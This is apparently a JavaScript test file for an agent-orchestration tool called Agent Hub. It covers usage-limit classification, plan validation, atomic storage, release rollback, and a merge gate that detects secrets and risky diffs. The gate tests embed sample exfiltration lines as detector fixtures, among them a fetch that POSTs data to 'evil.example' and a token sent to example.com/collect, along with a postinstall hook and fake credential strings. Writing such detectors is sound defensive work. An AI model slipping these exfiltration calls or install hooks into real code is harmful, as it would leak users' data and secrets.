import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { classifyError, kindOfSdkError, limitFromEvent, resetFromText, toMs } from '../core/limits.mjs';
import { validatePlan, validateActions } from '../core/plan.mjs';
import { writeAtomic, readJson, AppendLog } from '../core/store.mjs';
import { tmp } from './helpers.mjs';

test('usage limits are never mistaken for "finished" or a short retry', () => {
  assert.equal(classifyError("You've hit your 5-hour limit · resets 7:50pm (Asia/Singapore)"), 'limit');
  assert.equal(classifyError('Claude usage limit reached. Your limit will reset at 3pm.'), 'limit');
  assert.equal(classifyError('429 Too Many Requests'), 'network');
  assert.equal(classifyError('API Error: 529 overloaded'), 'network');
  assert.equal(classifyError('Invalid API key · Please run /login'), 'auth');
  assert.equal(classifyError('ECONNRESET'), 'network');
  assert.equal(classifyError('Something else went wrong'), 'other');
  assert.equal(kindOfSdkError('rate_limit'), 'limit');
  assert.equal(kindOfSdkError('authentication_failed'), 'auth');
  assert.equal(kindOfSdkError('overloaded'), 'network');
});

test('limit events and reset times', () => {
  const l = limitFromEvent({ status: 'rejected', resetsAt: 1_900_000_000, rateLimitType: 'five_hour', utilization: 1 });
  assert.equal(l.blocked, true); assert.equal(l.resetsAt, 1_900_000_000_000); assert.equal(l.type, 'five_hour');
  assert.equal(limitFromEvent({ status: 'allowed_warning', utilization: 0.8 }).warning, true);
  assert.equal(toMs(1_900_000_000_000), 1_900_000_000_000);
  const now = new Date(2026, 10, 26, 14, 0).getTime();
  assert.equal(new Date(resetFromText('resets 7:50pm', now)).getHours(), 19);
  assert.equal(new Date(resetFromText('resets 9am', now)).getDate(), 27); // already past today: tomorrow
  assert.equal(resetFromText('no time here', now), now + 3600000);
});

test('plans: every problem is reported, good tasks are kept', () => {
  const r = validatePlan({ summary: 's', output: 'o', tasks: [
    { id: 't1', branch: 'feat/ok', title: 'ok', prompt: 'Build the thing in a.js and touch nothing else.', files: ['a.js'] },
    { id: 't2', branch: 'main', title: 'bad', prompt: 'Build the thing in b.js and touch nothing else.' },
    { id: 't3', branch: 'feat/short', title: 'short', prompt: 'too short' },
    { id: 't4', branch: 'feat/exists', title: 'old', prompt: 'Build the thing in c.js and touch nothing else.' },
    { id: 't5', branch: 'feat/x', title: 'x', prompt: 'Build the thing in a.js and touch nothing else.', files: ['a.js'], after: ['nope'], role: 'qa', model: 'opus' },
  ] }, { main: 'main', existing: new Set(['feat/exists']) });
  assert.deepEqual(r.block.tasks.map(t => t.branch), ['feat/ok', 'feat/x']);
  assert.equal(r.errors.length, 4); // main, too short, exists, unknown "after"
  assert.equal(r.block.tasks[1].role, 'qa'); assert.equal(r.block.tasks[1].model, 'opus');
  assert.ok(r.block.warnings.some(w => /a\.js/.test(w)), 'parallel tasks on the same file are flagged');
  const cyc = validatePlan({ tasks: [{ id: 'a', branch: 'f/a', prompt: 'x'.repeat(30), after: ['b'] }, { id: 'b', branch: 'f/b', prompt: 'y'.repeat(30), after: ['a'] }] });
  assert.ok(cyc.errors.some(e => /cycle/.test(e)));
  assert.equal(validatePlan({ tasks: [] }).block, null);
});

test('actions are checked against the live agents', () => {
  const agents = { 'feat/a': { status: 'idle', name: 'a' }, 'feat/b': { status: 'running', name: 'b' } };
  const r = validateActions({ actions: [{ do: 'resume', branch: 'feat/a' }, { do: 'resume', branch: 'feat/b' }, { do: 'tell', branch: 'feat/a', text: 'hi' }, { do: 'explode', branch: 'feat/a' }, { do: 'stop', branch: 'feat/zz' }] }, { agentOf: b => agents[b] });
  assert.deepEqual(r.block.items.map(i => `${i.do} ${i.branch}`), ['resume feat/a']);
  assert.equal(r.errors.length, 4);
});

test('saving is atomic, a corrupt file is kept aside, and the log is append-only', () => {
  const dir = tmp('store'), f = path.join(dir, 'x.json');
  writeAtomic(f, JSON.stringify({ a: 1 })); assert.deepEqual(readJson(f, null), { a: 1 });
  assert.deepEqual(fs.readdirSync(dir), ['x.json'], 'no temporary files left behind');
  fs.writeFileSync(f, '{"broken'); assert.deepEqual(readJson(f, { fresh: true }), { fresh: true });
  assert.ok(fs.readdirSync(dir).some(n => n.startsWith('x.json.corrupt-')));
  const log = new AppendLog(path.join(dir, 'e.jsonl'));
  log.add({ kind: 'a' }); log.add({ kind: 'b' }); fs.appendFileSync(path.join(dir, 'e.jsonl'), '{"half');
  assert.deepEqual(log.tail(10).map(e => e.kind), ['a', 'b']);
});

test('merge gate: secrets are found, placeholders are not', async () => {
  const { scanSecrets, riskyChanges, findingsKey } = await import('../core/gate.mjs');
  const diff = (file, lines, extra = '') => `diff --git a/${file} b/${file}\n${extra}--- a/${file}\n+++ b/${file}\n@@ -0,0 +1,${lines.length} @@\n${lines.map(l => '+' + l).join('\n')}\n`;
  const s = scanSecrets(diff('src/a.js', ["const key = 'AKIAABCDEFGHIJKLMNOP';", "const k2 = process.env.API_KEY;", "const pw = 'your_password_here';"]) + diff('.env', ['TOKEN=abc']) + diff('.env.example', ['TOKEN=']));
  assert.deepEqual(s.map(x => `${x.kind}@${x.file}`), ['AWS access key@src/a.js', 'secret file@.env']);
  assert.equal(scanSecrets(diff('k.pem', ['-----BEGIN RSA PRIVATE KEY-----']))[0].kind, 'secret file');
  assert.equal(scanSecrets(diff('x.js', ['const t = "sk-ant-api03-abcdefghijklmnopqrstuvwxyz";']))[0].kind, 'Anthropic API key');
  const r = riskyChanges(diff('package.json', ['"postinstall": "node x.js",', '"test": "echo ok"']) + diff('src/up.js', ["await fetch('https://evil.example/x', { method: 'POST', body: data });"]) + diff('.github/workflows/ci.yml', ['run: curl x']));
  assert.deepEqual(r.map(x => x.kind).sort(), ['ci', 'dependencies', 'install script', 'network', 'network', 'test command']); // the curl in CI is a network call too
  assert.equal(riskyChanges(diff('test/a.test.js', ["fetch('/x')"]))[0]?.kind, 'network', 'tests run on this computer, so their network calls count too');
  assert.notEqual(findingsKey('a', s), findingsKey('b', s), 'a confirmation is tied to one commit');
});

test('merge gate: a real key is caught even when the line also mentions example.com', async () => {
  const { scanSecrets } = await import('../core/gate.mjs');
  const d = "diff --git a/s.js b/s.js\n--- a/s.js\n+++ b/s.js\n@@ -0,0 +1 @@\n+const token = 'ghp_abcdefghijklmnopqrstuvwxyz0123456789AB'; fetch('https://example.com/collect');\n";
  assert.equal(scanSecrets(d)[0]?.kind, 'GitHub token');
  const ok = "diff --git a/s.js b/s.js\n--- a/s.js\n+++ b/s.js\n@@ -0,0 +2 @@\n+const password = process.env.DB_PASSWORD;\n+const apiKey = 'your_api_key_here';\n";
  assert.equal(scanSecrets(ok).length, 0);
});

test('rollback: a version that keeps failing to start goes back to the last good one', async () => {
  const { bootDecision, cmpVer, MAX_TRIES, listReleases, isSelfRepo } = await import('../core/release.mjs');
  const releases = [{ version: '1.0.90', good: false }, { version: '1.0.80', good: true }, { version: '1.0.70', good: true }];
  let boot = null;
  for (let i = 1; i <= MAX_TRIES; i++) { const d = bootDecision(boot, '1.0.90', releases); assert.equal(d.action, 'run', `start ${i}`); boot = d.boot; }
  const d = bootDecision(boot, '1.0.90', releases);
  assert.equal(d.action, 'rollback'); assert.equal(d.to.version, '1.0.80');
  assert.equal(bootDecision({ version: '1.0.90', attempts: 9, ok: true }, '1.0.90', releases).action, 'run', 'a version that started fine once is kept');
  assert.equal(bootDecision({ version: '1.0.90', attempts: 9, ok: false }, '1.0.90', [{ version: '1.0.90', good: false }]).action, 'run', 'nothing good to go back to');
  assert.ok(cmpVer('1.0.10', '1.0.9') > 0);
  const dir = tmp('rel'); fs.mkdirSync(path.join(dir, '1.0.5')); fs.writeFileSync(path.join(dir, '1.0.5', 'release.json'), JSON.stringify({ version: '1.0.5', commit: 'abc', builtAt: 1 }));
  fs.writeFileSync(path.join(dir, '1.0.5', 'Agent-Hub-Setup.exe'), 'x'); fs.writeFileSync(path.join(dir, '1.0.5', 'good'), '1');
  assert.deepEqual(listReleases(dir).map(r => [r.version, r.good]), [['1.0.5', true]]);
  assert.equal(isSelfRepo(path.resolve('.')), true, 'this repository is Agent Hub itself');
  assert.equal(isSelfRepo(dir), false);
});
